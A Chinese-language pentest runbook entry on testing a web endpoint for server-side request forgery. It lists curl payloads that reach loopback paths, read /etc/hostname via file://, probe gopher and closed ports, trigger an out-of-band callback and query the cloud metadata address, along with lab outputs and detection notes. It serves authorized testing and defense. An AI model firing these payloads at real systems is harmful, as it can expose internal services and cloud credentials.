# SSRF 探测与失败分支（R-WEB-36）

- 服务：HTTP/Web 应用 ｜ 端口：`<PORT>` ｜ 动作：验证服务端 URL 获取能力、内网/本地文件访问和协议限制 ｜ 工具：`curl` ｜ 适用系统与版本：curl 8.x；本地靶场为 Python/Flask 的 URL 获取接口 ｜ 前提：获得授权；接口从请求参数读取 URL 并由服务端发起请求或读取资源 ｜ 占位符：`<TARGET_IP>`、`<PORT>`、`<CLOSED_PORT>`、`<CALLBACK_HOST>`、`<CALLBACK_PATH>` ｜ 证据状态：靶场实测

## 内网与本地文件访问验证

`curl -sS --get --data-urlencode 'url=http://<TARGET_IP>:<PORT>/internal' "http://<TARGET_IP>:<PORT>/fetch"`
条件：需要确认服务端能否访问同一主机上的内网/仅本地路径时使用。
作用：把服务端回环地址作为 URL 参数传入，观察响应是否返回内部路径内容；本地返回内部标记文本，说明接口存在服务端请求转发。
`curl -sS --get --data-urlencode 'url=file:///etc/hostname' "http://<TARGET_IP>:<PORT>/fetch"`
条件：后端使用允许 `file://` 的通用 URL 客户端且未做协议白名单时使用。
作用：验证服务端本地文件读取；本地返回主机名文本，说明需要限制协议和路径，而不只限制 HTTP 主机。
`curl -sS --get --data-urlencode 'url=gopher://<TARGET_IP>:<PORT>/_x' "http://<TARGET_IP>:<PORT>/fetch"`
条件：需要验证客户端对非 HTTP 协议的处理、是否存在协议白名单时使用。
作用：本地返回 `fetch_error=URLError: <urlopen error unknown url type: gopher>` 与 400，说明该客户端不支持 gopher；不同客户端/库的结果可能不同，不能据此断言所有协议都安全。

## 连接失败与带外回调

`curl -sS -w ' code=%{http_code}\n' --get --data-urlencode 'url=http://<TARGET_IP>:<CLOSED_PORT>/' "http://<TARGET_IP>:<PORT>/fetch"`
条件：需要区分“请求被过滤”与“连接被拒绝/超时”时使用。
作用：指向未监听端口，本地返回 `fetch_error=URLError: <urlopen error [Errno 111] Connection refused>` 与 400；错误类型和耗时是判断出站能力的依据。
`curl -sS --get --data-urlencode 'url=http://<CALLBACK_HOST>/<CALLBACK_PATH>' "http://<TARGET_IP>:<PORT>/fetch"`
条件：存在盲 SSRF 或需要确认服务端真实出站时使用；`<CALLBACK_HOST>` 必须是授权可控监听器。
作用：让服务端访问带外回连地址，监听端收到请求即证明服务端发起了连接；若没有回连，检查 DNS、出口策略、防火墙和代理设置。
`curl -sS --get --data-urlencode 'url=http://169.254.169.254/latest/meta-data/' "http://<TARGET_IP>:<PORT>/fetch"`
条件：仅在云环境授权测试且已允许访问元数据地址时使用；本地隔离靶场没有该地址。
作用：检查云元数据访问面；该地址可能被云厂商、网络策略或 WAF 拦截，需根据实际云环境与授权范围判断，不能直接外推到所有部署。

## 预期输出与失败分支

- 本地靶场对内网路径返回内部标记文本，对 `file:///etc/hostname` 返回主机名，对 gopher 返回 `unknown url type: gopher`，对关闭端口返回 `Connection refused` 与 400；这些分支分别对应“成功读取”“协议不支持”“连接失败”。
- 常见失败包括 URL 主机白名单/协议白名单、DNS 解析失败、禁止重定向、代理配置、IPv6 回环过滤、云元数据访问限制和请求超时；应记录原始状态码、错误文本和响应时间。
- 仅看到应用返回 400 或空响应不能证明没有 SSRF，可能只是回显被过滤或响应未渲染；带外回调和目标出站日志是更直接的证据。
- 本地测试只访问回环与系统文件，不向外部网络或云元数据地址探测；该分支在授权环境中才可使用。

## 对应检测观测

- 目标 Web 日志出现带 URL 参数的请求及内网地址、`file://`、`gopher://`、元数据地址等特征；应用侧日志可能出现 URL 解析异常和出站连接错误。
- 服务端所在网络的出口日志、DNS 查询日志、代理日志和防火墙日志可记录实际连接目标；带外监听器记录请求时间、源地址和路径。
- 内网服务日志可能出现来自 Web 服务器的异常访问；云环境中的元数据访问可能触发云审计或安全告警。

## 来源与许可

- 项目自行补写，MIT 许可；在 Kali GNU/Linux Rolling（WSL2）本地授权隔离靶场用 curl 实测内网路径、`file://`、gopher、关闭端口与错误响应；云元数据与带外回调命令按授权测试流程整理，本地未访问外部地址；相关机制见 [SSRF与出口控制](../../SSRF与出口控制/README.md)。
